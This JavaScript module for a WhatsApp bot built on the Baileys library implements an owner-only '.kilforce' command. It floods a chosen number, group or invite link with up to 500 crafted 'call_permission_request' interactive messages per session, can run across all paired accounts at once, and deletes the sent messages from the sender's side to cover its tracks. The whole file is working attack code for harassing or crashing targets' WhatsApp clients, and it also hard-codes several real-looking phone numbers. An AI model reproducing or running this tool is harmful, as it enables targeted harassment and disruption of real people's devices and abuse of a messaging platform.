'use strict';

/**
 * MR SAQIB MD :: Call Permission Interactive Flow Command (.kilforce)
 * ============================================================================
 * Features:
 *   - Strict Owner-Only access control (isOwner / isMasterOwner / permanent owners / @lid mapping)
 *   - Multi-session dispatch (.kilforce all <target> [count]) + single-session mode
 *   - WhatsApp registration & @lid -> @s.whatsapp.net resolution before dispatch
 *   - Per-relay timeout guard + adaptive consecutive-failure circuit breaker
 *   - Live in-place progress message editing + .kilforce status / .kilforce stop [all]
 *   - Non-blocking self-device chat cleanup via chatModify(deleteForMe) (disable with noclean)
 * ============================================================================
 */

const crypto = require('crypto');
const { generateWAMessageFromContent, jidNormalizedUser, proto } = require('@whiskeysockets/baileys');
const ownerManager = require('../utils/ownerManager');

const DEFAULT_ROUNDS = 500;
const MAX_ROUNDS = 500;
const SEND_DELAY_MS = 100;
const RELAY_TIMEOUT_MS = 10000;
const MAX_CONSECUTIVE_FAILS = 12;
const PROGRESS_EDIT_INTERVAL_MS = 2500;

const PERMANENT_OWNER_NUMBERS = new Set([
  '923175289756',
  '923558806050',
  '923176263788',
  '923286037243',
  '923140948820'
]);

const activeKilforceRuns = new Map();

const CALL_PERMISSION_ADDITIONAL_NODES = [
  {
    tag: 'biz',
    attrs: {},
    content: [
      {
        tag: 'interactive',
        attrs: { type: 'native_flow', v: '1' },
        content: [{ tag: 'native_flow', attrs: { v: '2', name: 'call_permission_request' } }]
      }
    ]
  }
];

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

function onlyDigits(s) {
  return String(s || '').replace(/[^0-9]/g, '');
}

function normalizeTargetNumber(rawDigits) {
  let d = onlyDigits(rawDigits);
  if (d.startsWith('00')) d = d.slice(2);
  if (d.startsWith('03') && d.length === 11) d = '92' + d.slice(1);
  else if (d.startsWith('3') && d.length === 10) d = '92' + d;
  return d;
}

function clampRounds(rawVal, fallback = DEFAULT_ROUNDS) {
  const n = parseInt(String(rawVal || ''), 10);
  if (!Number.isFinite(n) || n <= 0) return fallback;
  return Math.min(Math.max(n, 1), MAX_ROUNDS);
}

function withTimeout(promise, ms, label = 'Operation timeout') {
  let timer = null;
  const timeoutPromise = new Promise((_, reject) => {
    timer = setTimeout(() => reject(new Error(label)), ms);
  });
  return Promise.race([Promise.resolve(promise), timeoutPromise]).finally(() => {
    if (timer) clearTimeout(timer);
  });
}

function buildProgressBar(done, total, width = 12) {
  const safeTotal = Math.max(1, total);
  const ratio = Math.min(1, Math.max(0, done / safeTotal));
  const filled = Math.round(ratio * width);
  return `${'█'.repeat(filled)}${'░'.repeat(width - filled)} ${Math.round(ratio * 100)}%`;
}

function isAuthorizedOwnerCaller(msg, isOwner, isMasterOwner, sock = null) {
  if (isOwner || isMasterOwner) return true;
  try {
    const isFromMe = Boolean(msg?.key?.fromMe);
    // When fromMe is true on a 3rd-party paired session, caller identity is strictly sock.user (never remoteJid).
    const candidates = isFromMe
      ? [sock?.user?.id, sock?.user?.lid]
      : (String(msg?.key?.remoteJid || '').endsWith('@g.us')
          ? [msg?.key?.participantAlt, msg?.key?.participant]
          : [msg?.key?.remoteJidAlt, msg?.key?.remoteJid]);

    for (const rawSender of candidates) {
      if (!rawSender) continue;
      const bare = String(rawSender).split('@')[0].split(':')[0];
      const digits = normalizeTargetNumber(bare);
      if (digits && PERMANENT_OWNER_NUMBERS.has(digits)) return true;

      if (String(rawSender).endsWith('@lid') && bare) {
        const linked = ownerManager.getLinkedPhoneForLid?.(onlyDigits(bare), sock);
        const linkedDigits = normalizeTargetNumber(linked);
        if (linkedDigits && PERMANENT_OWNER_NUMBERS.has(linkedDigits)) return true;
      }
    }
  } catch (_) {}
  return false;
}

async function resolveTargetJid(jid, sock, msg) {
  if (!jid) return jid;
  if (!String(jid).endsWith('@lid')) {
    try {
      return jidNormalizedUser(jid);
    } catch (_) {
      return jid;
    }
  }

  try {
    if (msg?.key?.remoteJid === jid && msg?.key?.remoteJidAlt && String(msg.key.remoteJidAlt).endsWith('@s.whatsapp.net')) {
      return jidNormalizedUser(msg.key.remoteJidAlt);
    }
    if (msg?.key?.participant === jid && msg?.key?.participantAlt && String(msg.key.participantAlt).endsWith('@s.whatsapp.net')) {
      return jidNormalizedUser(msg.key.participantAlt);
    }

    const lidDigits = onlyDigits(String(jid).split('@')[0].split(':')[0]);
    const linked = ownerManager.getLinkedPhoneForLid?.(lidDigits, sock);
    if (linked) {
      const pnDigits = normalizeTargetNumber(linked);
      if (pnDigits.length >= 8) return `${pnDigits}@s.whatsapp.net`;
    }

    const mappedPn = await sock?.signalRepository?.lidMapping?.getPNForLID?.(jid);
    if (mappedPn) {
      const pnDigits = normalizeTargetNumber(String(mappedPn).split('@')[0].split(':')[0]);
      if (pnDigits.length >= 8) return `${pnDigits}@s.whatsapp.net`;
    }
  } catch (_) {}

  return jid;
}

function isSocketLive(s) {
  if (!s || !s.user?.id || typeof s.relayMessage !== 'function') return false;
  const w = s.ws;
  if (!w) return false;
  if (typeof w.isOpen === 'boolean') return w.isOpen;
  if (typeof w.socket?.readyState === 'number') return w.socket.readyState === 1;
  if (typeof w.readyState === 'number') return w.readyState === 1;
  return false;
}

function collectWorkerSockets(primarySock, sessionsMap = null, useAllSessions = false) {
  if (!useAllSessions) {
    return isSocketLive(primarySock)
      ? [{ account: onlyDigits((primarySock.user?.id || '').split('@')[0].split(':')[0]) || 'primary', sock: primarySock }]
      : [];
  }

  const candidates = [];
  if (primarySock) candidates.push(primarySock);

  try {
    const activeSocks = globalThis.ProBoySessionManager?.getActiveSocks?.() || [];
    candidates.push(...activeSocks);
  } catch (_) {}

  try {
    const allSessions = globalThis.ProBoySessionManager?.getSessions?.() || {};
    for (const sess of Object.values(allSessions)) {
      if (sess?.isConnected && sess?.sock) candidates.push(sess.sock);
    }
  } catch (_) {}

  try {
    if (sessionsMap) {
      const vals = sessionsMap instanceof Map ? sessionsMap.values() : Object.values(sessionsMap);
      for (const v of vals) {
        if (v?.sock && (v.isConnected !== false)) candidates.push(v.sock);
      }
    }
  } catch (_) {}

  const seen = new Set();
  const workers = [];
  for (const s of candidates) {
    if (!isSocketLive(s)) continue;
    const acct = normalizeTargetNumber(String(s.user?.id || '').split('@')[0].split(':')[0]);
    if (!acct || seen.has(acct)) continue;
    seen.add(acct);
    workers.push({ account: acct, sock: s });
  }
  return workers;
}

async function verifyTargetOnWhatsApp(sock, targetJid) {
  if (!targetJid || !String(targetJid).endsWith('@s.whatsapp.net') || typeof sock?.onWhatsApp !== 'function') {
    return { valid: true, jid: targetJid };
  }
  try {
    const res = await withTimeout(sock.onWhatsApp(targetJid), 5000, 'onWhatsApp timeout');
    if (Array.isArray(res) && res.length > 0) {
      const entry = res[0];
      if (entry && entry.exists === false) {
        return { valid: false, jid: targetJid };
      }
      if (entry?.jid) {
        return { valid: true, jid: entry.jid };
      }
    }
  } catch (_) {
    // Proceed cleanly on lookup timeout/error so transient WA queries never block execution
  }
  return { valid: true, jid: targetJid };
}

function scheduleSelfDelete(sock, targetJid, msgId, timestampSec, cleanupPending) {
  if (!msgId || typeof sock?.chatModify !== 'function') return;
  const task = (async () => {
    try {
      await sleep(1500);
      await withTimeout(
        sock.chatModify(
          {
            deleteForMe: {
              deleteMedia: true,
              key: { id: msgId, remoteJid: targetJid, fromMe: true },
              timestamp: Number(timestampSec || Math.floor(Date.now() / 1000))
            }
          },
          targetJid
        ),
        5000,
        'deleteForMe timeout'
      );
    } catch (_) {}
  })();
  cleanupPending.push(task);
  if (cleanupPending.length > 40) {
    cleanupPending.shift();
  }
}

async function CallOldXT(sock, target, rounds = DEFAULT_ROUNDS, options = {}) {
  const total = clampRounds(rounds, DEFAULT_ROUNDS);
  const resolvedTarget = await resolveTargetJid(target, sock, options.msg);
  const runState = options.runState || { stopped: false };
  const selfClean = options.selfClean !== false;
  const delayMs = Number.isFinite(options.delayMs) ? Math.max(0, options.delayMs) : SEND_DELAY_MS;
  const cleanupPending = [];

  console.log(`[CALL PERM] Sending to ${resolvedTarget} (${total}x)`);

  const IM = proto.Message.InteractiveMessage;
  const interactive = IM.create({
    header: IM.Header.create({ hasMediaAttachment: false }),
    body: IM.Body.create({ text: '@gratler' }),
    nativeFlowMessage: IM.NativeFlowMessage.create({
      messageParamsJson: '{}',
      buttons: [
        {
          name: 'call_permission_request',
          buttonParamsJson: JSON.stringify({
            icon: 'DEFAULT',
            action_selected: {}
          })
        }
      ],
      messageVersion: 1
    })
  });

  const buildPayload = () => ({
    messageContextInfo: {
      deviceListMetadata: {},
      deviceListMetadataVersion: 2,
      messageSecret: crypto.randomBytes(32)
    },
    interactiveMessage: interactive
  });

  let normalizedUserJid;
  try {
    const rawOwnJid = String(resolvedTarget).endsWith('@lid') && sock.user?.lid ? sock.user.lid : sock.user?.id;
    normalizedUserJid = rawOwnJid ? jidNormalizedUser(rawOwnJid) : undefined;
  } catch (_) {
    normalizedUserJid = sock.user?.id || undefined;
  }

  let success = 0;
  let fail = 0;
  let consecutiveFails = 0;
  let aborted = false;
  let abortReason = '';

  for (let i = 0; i < total; i++) {
    if (runState.stopped) {
      aborted = true;
      abortReason = 'Stopped by owner';
      break;
    }

    try {
      const built = generateWAMessageFromContent(resolvedTarget, buildPayload(), {
        userJid: normalizedUserJid
      });
      if (built?.key?.id && built.message && globalThis.messageLogs && typeof globalThis.messageLogs === 'object') {
        globalThis.messageLogs[built.key.id] = {
          rawMessage: built.message,
          text: '',
          remoteJid: resolvedTarget,
          fromMe: true,
          timestamp: Date.now()
        };
      }
      await withTimeout(
        sock.relayMessage(resolvedTarget, built.message, {
          messageId: built.key.id,
          additionalNodes: CALL_PERMISSION_ADDITIONAL_NODES,
          useCachedGroupMetadata: true
        }),
        RELAY_TIMEOUT_MS,
        'Relay timeout'
      );
      success++;
      consecutiveFails = 0;
      if (typeof options.onProgress === 'function') {
        options.onProgress({ index: i + 1, total, success, fail, ok: true });
      }
      if (selfClean && built?.key?.id) {
        scheduleSelfDelete(sock, resolvedTarget, built.key.id, built.messageTimestamp, cleanupPending);
      }
      console.log(`[OK] ${i + 1}/${total} (S: ${success} | F: ${fail})`);
    } catch (e) {
      fail++;
      consecutiveFails++;
      const errMsg = String(e?.message || e || 'Relay failed');
      if (typeof options.onProgress === 'function') {
        options.onProgress({ index: i + 1, total, success, fail, ok: false, error: errMsg });
      }
      console.log(`[FAIL] ${i + 1}/${total}: ${errMsg} (S: ${success} | F: ${fail})`);

      if (/connection closed|not open|logged out|stream errored/i.test(errMsg)) {
        abortReason = errMsg;
        break;
      }
      if (consecutiveFails >= MAX_CONSECUTIVE_FAILS) {
        abortReason = `Circuit breaker (${MAX_CONSECUTIVE_FAILS} consecutive failures: ${errMsg})`;
        break;
      }
      if (consecutiveFails >= 4) {
        await sleep(350);
      }
    }

    if (i + 1 < total && !runState.stopped && delayMs > 0) {
      await sleep(delayMs);
    }
  }

  if (cleanupPending.length > 0) {
    await Promise.race([Promise.allSettled(cleanupPending), sleep(2000)]);
  }

  console.log(`[DONE] Success: ${success} | Fail: ${fail}${aborted ? ' (STOPPED)' : ''}`);
  return { success, fail, total, target: resolvedTarget, aborted, abortReason };
}

function extractContextInfo(msg) {
  let content = msg?.message;
  for (let depth = 0; depth < 6 && content; depth++) {
    if (content.ephemeralMessage?.message) {
      content = content.ephemeralMessage.message;
    } else if (content.viewOnceMessage?.message) {
      content = content.viewOnceMessage.message;
    } else if (content.viewOnceMessageV2?.message) {
      content = content.viewOnceMessageV2.message;
    } else if (content.viewOnceMessageV2Extension?.message) {
      content = content.viewOnceMessageV2Extension.message;
    } else if (content.deviceSentMessage?.message) {
      content = content.deviceSentMessage.message;
    } else if (content.editedMessage?.message?.protocolMessage?.editedMessage) {
      content = content.editedMessage.message.protocolMessage.editedMessage;
    } else if (content.documentWithCaptionMessage?.message) {
      content = content.documentWithCaptionMessage.message;
    } else {
      break;
    }
  }
  if (!content || typeof content !== 'object') return {};
  return (
    content.extendedTextMessage?.contextInfo ||
    content.imageMessage?.contextInfo ||
    content.videoMessage?.contextInfo ||
    content.documentMessage?.contextInfo ||
    content.audioMessage?.contextInfo ||
    content.buttonsResponseMessage?.contextInfo ||
    content.listResponseMessage?.contextInfo ||
    content.templateButtonReplyMessage?.contextInfo ||
    {}
  );
}

function parseKilforceArgs(rawArgs = [], from, contextInfo = {}) {
  const rawTokens = rawArgs.map((t) => String(t || '').trim()).filter(Boolean);
  // Normalize spaced pipe syntax: ["923001234567", "|", "50"] -> ["923001234567|50"]
  const tokens = [];
  for (let i = 0; i < rawTokens.length; i++) {
    const cur = rawTokens[i];
    if (cur === '|' && tokens.length > 0 && i + 1 < rawTokens.length) {
      tokens[tokens.length - 1] = `${tokens[tokens.length - 1]}|${rawTokens[i + 1]}`;
      i++;
    } else if (cur.endsWith('|') && i + 1 < rawTokens.length) {
      tokens.push(`${cur}${rawTokens[i + 1]}`);
      i++;
    } else if (cur.startsWith('|') && tokens.length > 0) {
      tokens[tokens.length - 1] = `${tokens[tokens.length - 1]}${cur}`;
    } else {
      tokens.push(cur);
    }
  }

  let allSessions = false;
  let selfClean = true;
  const remaining = [];

  for (const tok of tokens) {
    const lower = tok.toLowerCase();
    if (lower === 'all' || lower === '--all' || lower === '-all') {
      allSessions = true;
    } else if (lower === 'noclean' || lower === '--noclean') {
      selfClean = false;
    } else if (lower === 'clean' || lower === '--clean') {
      selfClean = true;
    } else {
      remaining.push(tok);
    }
  }

  return {
    allSessions,
    selfClean,
    firstArg: remaining[0] || '',
    secondArg: remaining[1] || '',
    remaining,
    mentionedJid: contextInfo?.mentionedJid?.[0] || '',
    quotedParticipant: contextInfo?.participant || '',
    from
  };
}

async function resolveTargetAndCount(parsed, sock, from) {
  const { remaining, mentionedJid, quotedParticipant } = parsed;
  let targetJid = quotedParticipant || from;
  let count = DEFAULT_ROUNDS;
  let explicitTarget = false;
  let countSet = false;

  const trySetCount = (tok) => {
    if (!tok || countSet) return false;
    if (/^\d{1,4}$/.test(tok)) {
      count = clampRounds(tok);
      countSet = true;
      return true;
    }
    return false;
  };

  for (let i = 0; i < remaining.length; i++) {
    const tok = remaining[i];

    if (/^(gc|group|here|chat)$/i.test(tok)) {
      targetJid = from;
      explicitTarget = true;
      continue;
    }

    if (tok.includes('chat.whatsapp.com/')) {
      const linkMatch = tok.match(/chat\.whatsapp\.com\/([A-Za-z0-9_-]+)/i);
      if (!linkMatch) {
        return { error: '❌ Invalid WhatsApp group link!' };
      }
      try {
        const groupInfo = await withTimeout(sock.groupGetInviteInfo(linkMatch[1]), 10000, 'Invite lookup timeout');
        targetJid = groupInfo.id.endsWith('@g.us') ? groupInfo.id : `${groupInfo.id}@g.us`;
        explicitTarget = true;
      } catch (e) {
        return { error: `❌ Could not resolve group invite: ${e.message}` };
      }
      continue;
    }

    if (tok.endsWith('@g.us') || tok.endsWith('@s.whatsapp.net') || tok.endsWith('@lid')) {
      targetJid = tok;
      explicitTarget = true;
      continue;
    }

    if (tok.includes('|')) {
      const [leftRaw, rightRaw] = tok.split('|');
      const left = (leftRaw || '').trim();
      const right = (rightRaw || '').trim();
      if (right && /^\d+$/.test(right)) {
        count = clampRounds(right);
        countSet = true;
      }
      if (left.startsWith('@')) {
        const leftDigits = normalizeTargetNumber(left.slice(1));
        if (mentionedJid) {
          targetJid = mentionedJid;
          explicitTarget = true;
        } else if (leftDigits && leftDigits.length >= 7) {
          targetJid = `${leftDigits}@s.whatsapp.net`;
          explicitTarget = true;
        }
      } else {
        const digits = normalizeTargetNumber(left);
        if (!digits || digits.length < 7) {
          return { error: '❌ Invalid target number! Example: *.kilforce 923xxxxxxxxx|500*' };
        }
        targetJid = `${digits}@s.whatsapp.net`;
        explicitTarget = true;
      }
      continue;
    }

    if (tok.startsWith('@')) {
      if (mentionedJid) {
        targetJid = mentionedJid;
        explicitTarget = true;
      } else {
        const mentionDigits = normalizeTargetNumber(tok.slice(1));
        if (mentionDigits && mentionDigits.length >= 7) {
          targetJid = `${mentionDigits}@s.whatsapp.net`;
          explicitTarget = true;
        }
      }
      continue;
    }

    if (!explicitTarget && /^\+?\d{7,16}$/.test(tok)) {
      const digits = normalizeTargetNumber(tok);
      targetJid = `${digits}@s.whatsapp.net`;
      explicitTarget = true;
      continue;
    }

    // Handle spaced phone numbers like "+92 300 1234567"
    if (!explicitTarget && tok.startsWith('+') && i + 1 < remaining.length) {
      const joined = remaining.slice(i).join('');
      if (/^\+?\d{7,16}$/.test(joined)) {
        const digits = normalizeTargetNumber(joined);
        targetJid = `${digits}@s.whatsapp.net`;
        explicitTarget = true;
        break;
      }
    }

    if (trySetCount(tok)) continue;
  }

  return { targetJid, count };
}

async function kilforceCommand(sock, from, msg, isOwner, args = [], isMasterOwner = false, sessionsMap = null) {
  if (!isAuthorizedOwnerCaller(msg, isOwner, isMasterOwner, sock)) {
    return await sock.sendMessage(
      from,
      { text: '❌ *Sirf Bot Owner is command ko use kar sakta hai!*' },
      { quoted: msg }
    );
  }

  const runKey = `${sock?.user?.id || 'bot'}::${from}`;
  const contextInfo = extractContextInfo(msg);
  const parsed = parseKilforceArgs(args, from, contextInfo);
  const { allSessions, selfClean, firstArg, secondArg } = parsed;

  if (/^(status|list|active)$/i.test(firstArg)) {
    if (activeKilforceRuns.size === 0) {
      return await sock.sendMessage(from, { text: 'ℹ️ *Abhi koi active .kilforce job nahi chal raha.*' }, { quoted: msg });
    }
    const lines = [];
    for (const [, st] of activeKilforceRuns.entries()) {
      const elapsedSec = Math.max(1, Math.round((Date.now() - st.startedAt) / 1000));
      lines.push(`• \`${st.target}\` — ${st.done}/${st.total} (✔️ ${st.success} | ❌ ${st.fail}) [${elapsedSec}s]`);
    }
    return await sock.sendMessage(
      from,
      { text: `⚡ *ACTIVE KILFORCE JOBS (${activeKilforceRuns.size})*\n\n${lines.join('\n')}` },
      { quoted: msg }
    );
  }

  if (/^(stop|cancel|abort|off)$/i.test(firstArg)) {
    const stopAll = allSessions || /^(all|everything)$/i.test(secondArg);
    if (stopAll) {
      let countStopped = 0;
      for (const st of activeKilforceRuns.values()) {
        st.stopped = true;
        countStopped++;
      }
      return await sock.sendMessage(
        from,
        {
          text: countStopped > 0
            ? `🛑 *Stopped ${countStopped} active kilforce job(s)!*`
            : 'ℹ️ *Abhi koi active kilforce run nahi chal raha.*'
        },
        { quoted: msg }
      );
    }
    const active = activeKilforceRuns.get(runKey);
    if (active) {
      active.stopped = true;
      return await sock.sendMessage(from, { text: '🛑 *Kilforce stop signal bhej diya gaya hai!*' }, { quoted: msg });
    }
    return await sock.sendMessage(from, { text: 'ℹ️ *Is chat mein koi active kilforce run nahi chal raha.*' }, { quoted: msg });
  }

  if (/^(help|info|usage|\?)$/i.test(firstArg)) {
    return await sock.sendMessage(
      from,
      {
        text:
`╭━━━〔 ⚡ *KILFORCE ULTRA (OWNER ONLY)* ⚡ 〕━━━┈⊷
┃ 📌 *Commands:*
┃ • *.kilforce* (Current chat / quoted user par ${DEFAULT_ROUNDS}x)
┃ • *.kilforce <count>* (1-${MAX_ROUNDS})
┃ • *.kilforce <number>* / *.kilforce <number>|<count>*
┃ • *.kilforce @user* [count]
┃ • *.kilforce https://chat.whatsapp.com/xxx* [count]
┃ • *.kilforce gc* [count] (Force current chat/group)
┃ • *.kilforce all <number>|<count>* (All live sessions)
┃ • *.kilforce noclean* (Keep sent cards in owner chat)
┃ • *.kilforce status* | *.kilforce stop* [all]
┃
┃ 🔒 *Access:* Strictly Bot Owner Only
╰━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┈⊷`
      },
      { quoted: msg }
    );
  }

  const resolvedArgs = await resolveTargetAndCount(parsed, sock, from);
  if (resolvedArgs.error) {
    return await sock.sendMessage(from, { text: resolvedArgs.error }, { quoted: msg });
  }
  const targetJid = resolvedArgs.targetJid;
  const count = resolvedArgs.count;

  if (activeKilforceRuns.has(runKey)) {
    return await sock.sendMessage(
      from,
      { text: '⏳ *Is chat mein ek kilforce run already chal raha hai!* Rokne ke liye *.kilforce stop* likhein.' },
      { quoted: msg }
    );
  }

  const mentionedList = Array.isArray(contextInfo?.mentionedJid) ? contextInfo.mentionedJid : [];
  let resolvedTarget = await resolveTargetJid(targetJid, sock, msg);
  const protectedCheckList = [targetJid, resolvedTarget, ...mentionedList];
  let hitProtected = false;
  for (const cand of protectedCheckList) {
    if (cand && await ownerManager.isProtectedOwnerTarget(cand, sock, msg)) {
      hitProtected = true;
      break;
    }
  }
  if (hitProtected) {
    await sock.sendMessage(from, { react: { text: '🚫', key: msg.key } }).catch(() => {});
    return await sock.sendMessage(
      from,
      { text: '❌ *Access Denied:* Owner number par yeh command allowed nahi hai!' },
      { quoted: msg }
    );
  }

  const waCheck = await verifyTargetOnWhatsApp(sock, resolvedTarget);
  if (!waCheck.valid) {
    return await sock.sendMessage(
      from,
      { text: `❌ *Target WhatsApp par registered nahi hai:* \`${resolvedTarget}\`` },
      { quoted: msg }
    );
  }
  resolvedTarget = waCheck.jid;

  if (await ownerManager.isProtectedOwnerTarget(resolvedTarget, sock, msg)) {
    await sock.sendMessage(from, { react: { text: '🚫', key: msg.key } }).catch(() => {});
    return await sock.sendMessage(
      from,
      { text: '❌ *Access Denied:* Owner number par yeh command allowed nahi hai!' },
      { quoted: msg }
    );
  }

  const workers = collectWorkerSockets(sock, sessionsMap, allSessions);
  if (workers.length === 0) {
    return await sock.sendMessage(from, { text: '❌ *Koi live WhatsApp socket available nahi hai.*' }, { quoted: msg });
  }

  const totalPlanned = count * workers.length;
  const runState = {
    stopped: false,
    startedAt: Date.now(),
    target: resolvedTarget,
    total: totalPlanned,
    done: 0,
    success: 0,
    fail: 0
  };
  activeKilforceRuns.set(runKey, runState);

  await sock.sendMessage(from, { react: { text: '⚡', key: msg.key } }).catch(() => {});
  const startText =
`⚡ *KILFORCE ULTRA STARTED*
🎯 *Target:* \`${resolvedTarget}\`
📡 *Sessions:* ${workers.length} | *Per Session:* ${count}x
📊 *Progress:* ${buildProgressBar(0, totalPlanned)} (0/${totalPlanned})
🛡️ *Self-Clean:* ${selfClean ? 'ON' : 'OFF'}`;

  const statusMsg = await sock.sendMessage(from, { text: startText }, { quoted: msg }).catch(() => null);
  let lastEditAt = Date.now();
  let editInFlight = false;
  let activeEditPromise = null;

  const maybeUpdateProgress = (force = false) => {
    if (!statusMsg?.key || editInFlight) return;
    const now = Date.now();
    if (!force && now - lastEditAt < PROGRESS_EDIT_INTERVAL_MS) return;
    lastEditAt = now;
    editInFlight = true;
    const elapsedSec = Math.max(1, (now - runState.startedAt) / 1000);
    const rate = (runState.done / elapsedSec).toFixed(1);
    const progressText =
`⚡ *KILFORCE ULTRA RUNNING*
🎯 *Target:* \`${resolvedTarget}\`
📊 *Progress:* ${buildProgressBar(runState.done, totalPlanned)}
📦 *Sent:* ${runState.done}/${totalPlanned} | ✔️ ${runState.success} | ❌ ${runState.fail}
🚀 *Speed:* ${rate} msg/s | ⏱️ ${elapsedSec.toFixed(1)}s`;
    activeEditPromise = Promise.resolve(sock.sendMessage(from, { text: progressText, edit: statusMsg.key }))
      .catch(() => {})
      .finally(() => {
        editInFlight = false;
        activeEditPromise = null;
      });
  };

  try {
    const results = await Promise.all(
      workers.map((w) =>
        CallOldXT(w.sock, resolvedTarget, count, {
          msg,
          runState,
          selfClean,
          onProgress: ({ ok }) => {
            runState.done++;
            if (ok) runState.success++;
            else runState.fail++;
            maybeUpdateProgress(false);
          }
        })
      )
    );

    const totalSuccess = results.reduce((sum, r) => sum + r.success, 0);
    const totalFail = results.reduce((sum, r) => sum + r.fail, 0);
    const wasAborted = results.some((r) => r.aborted);
    const notes = [...new Set(results.map((r) => r.abortReason).filter(Boolean))];
    const totalSec = Math.max(0.1, (Date.now() - runState.startedAt) / 1000);
    const avgRate = ((totalSuccess + totalFail) / totalSec).toFixed(1);

    await sock.sendMessage(from, { react: { text: wasAborted ? '🛑' : '✅', key: msg.key } }).catch(() => {});
    const statusHeader = wasAborted ? '🛑 *KILFORCE STOPPED*' : '✅ *KILFORCE ULTRA COMPLETED*';
    const finalText =
`${statusHeader}
🎯 *Target:* \`${resolvedTarget}\`
📡 *Sessions:* ${workers.length} | *Time:* ${totalSec.toFixed(1)}s (${avgRate} msg/s)
✔️ *Success:* ${totalSuccess}/${totalPlanned}
❌ *Failed:* ${totalFail}
🛡️ *Self-Clean:* ${selfClean ? 'Active' : 'OFF'}${notes.length ? `\n⚠️ *Note:* ${notes.join('; ')}` : ''}
⚡ *Powered by SAQIB*`;

    if (activeEditPromise) {
      await Promise.race([activeEditPromise, sleep(2000)]);
    }

    if (statusMsg?.key) {
      const edited = await sock.sendMessage(from, { text: finalText, edit: statusMsg.key }).catch(() => null);
      if (!edited) {
        await sock.sendMessage(from, { text: finalText }, { quoted: msg });
      }
    } else {
      await sock.sendMessage(from, { text: finalText }, { quoted: msg });
    }
  } catch (err) {
    await sock.sendMessage(from, { react: { text: '❌', key: msg.key } }).catch(() => {});
    await sock.sendMessage(from, { text: `❌ *Kilforce error:* ${err.message}` }, { quoted: msg });
  } finally {
    if (activeKilforceRuns.get(runKey) === runState) {
      activeKilforceRuns.delete(runKey);
    }
  }
}

module.exports = {
  CallOldXT,
  kilforceCommand
};